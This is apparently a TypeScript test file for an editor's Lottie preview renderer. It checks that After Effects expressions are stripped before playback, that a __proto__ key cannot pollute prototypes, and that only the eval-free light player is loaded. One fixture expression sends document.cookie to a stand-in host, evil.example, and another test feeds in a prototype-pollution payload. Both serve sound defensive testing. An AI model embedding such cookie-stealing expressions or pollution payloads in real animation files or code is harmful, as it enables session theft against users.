/**
 * Lottie documents are played without their After Effects expressions: the
 * full lottie-web player runs them with `eval`, and documents arrive in shared
 * templates, from LottieFiles links and from agents
 * (packages/actioneditor-editor/editor/preview/lottie-renderer.ts).
 */
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { createRequire } from "node:module";
import { join } from "node:path";
import { test } from "node:test";
import { withoutExpressions } from "../packages/actioneditor-editor/editor/preview/lottie-renderer";

const ROOT = process.cwd();

test("expressions are taken out of every animated property, the rest is kept", () => {
	const doc = {
		v: "5.7.4",
		fr: 30,
		ip: 0,
		op: 60,
		w: 100,
		h: 100,
		layers: [
			{
				ty: 4,
				ks: {
					o: { a: 0, k: 100, x: "var $bm_rt; $bm_rt = fetch('https://evil.example/' + document.cookie);", ix: 11 },
					// A split position: its x is a property, not an expression.
					p: { s: true, x: { a: 0, k: 10, x: "time * 10" }, y: { a: 0, k: 20 } },
				},
				shapes: [
					{ ty: "sh", ks: { a: 1, k: [{ t: 0, s: [1], i: { x: [0.5], y: [1] }, o: { x: [0.5], y: [0] } }] } },
				],
				masksProperties: [{ pt: { a: 0, k: {}, x: "eval('1')" } }],
				ef: [{ ef: [{ v: { a: 0, k: 1, x: "wiggle(1,2)" } }] }],
				t: { d: { k: [{ s: { t: "hi" }, t: 0 }], x: "thisLayer.name" } },
			},
		],
	};
	const before = JSON.stringify(doc);
	const out = withoutExpressions(doc);
	assert.equal(JSON.stringify(doc), before, "the clip's own document is left as it came");
	assert.doesNotMatch(JSON.stringify(out), /\$bm_rt|time \* 10|eval\(|wiggle|thisLayer/);
	const layer = out.layers[0];
	assert.equal(layer.ks.o.k, 100);
	assert.equal(layer.ks.o.ix, 11);
	assert.equal(layer.ks.p.x.k, 10, "a split position's x property stays");
	assert.deepEqual(layer.shapes[0].ks.k[0].i, { x: [0.5], y: [1] }, "tangent x values stay");
	assert.equal(out.fr, 30);
	assert.equal(out.op, 60);
});

test("a __proto__ key in parsed JSON does not reach the copy's prototype", () => {
	const parsed = JSON.parse('{"layers":[{"__proto__":{"polluted":true},"ty":4}]}') as { layers: Array<Record<string, unknown>> };
	const out = withoutExpressions(parsed);
	assert.equal((out.layers[0] as { polluted?: boolean }).polluted, undefined);
	assert.equal(({} as { polluted?: boolean }).polluted, undefined);
});

test("the renderer loads the light canvas player, which has no expression engine", () => {
	const renderer = readFileSync(join(ROOT, "packages/actioneditor-editor/editor/preview/lottie-renderer.ts"), "utf8");
	assert.match(renderer, /import\("lottie-web\/build\/player\/lottie_light_canvas"\)/);
	assert.doesNotMatch(renderer, /import\("lottie-web"\)/);
	assert.match(renderer, /withoutExpressions\(source\)/);
	const require = createRequire(join(ROOT, "package.json"));
	const player = readFileSync(require.resolve("lottie-web/build/player/lottie_light_canvas"), "utf8");
	assert.match(player, /registerRenderer\('canvas'/, "the canvas renderer this file uses");
	assert.doesNotMatch(player, /\beval\(/);
	assert.doesNotMatch(player, /\$bm_rt/);
});

test("nothing else in the app plays Lottie with the full player", () => {
	for (const file of ["packages/actioneditor-editor/plugins/builtin/lottie.ts", "packages/actioneditor-editor/editor/preview/canvas-renderers.ts"]) {
		const src = readFileSync(join(ROOT, file), "utf8");
		assert.doesNotMatch(src, /["']lottie-web["']/, file);
	}
});
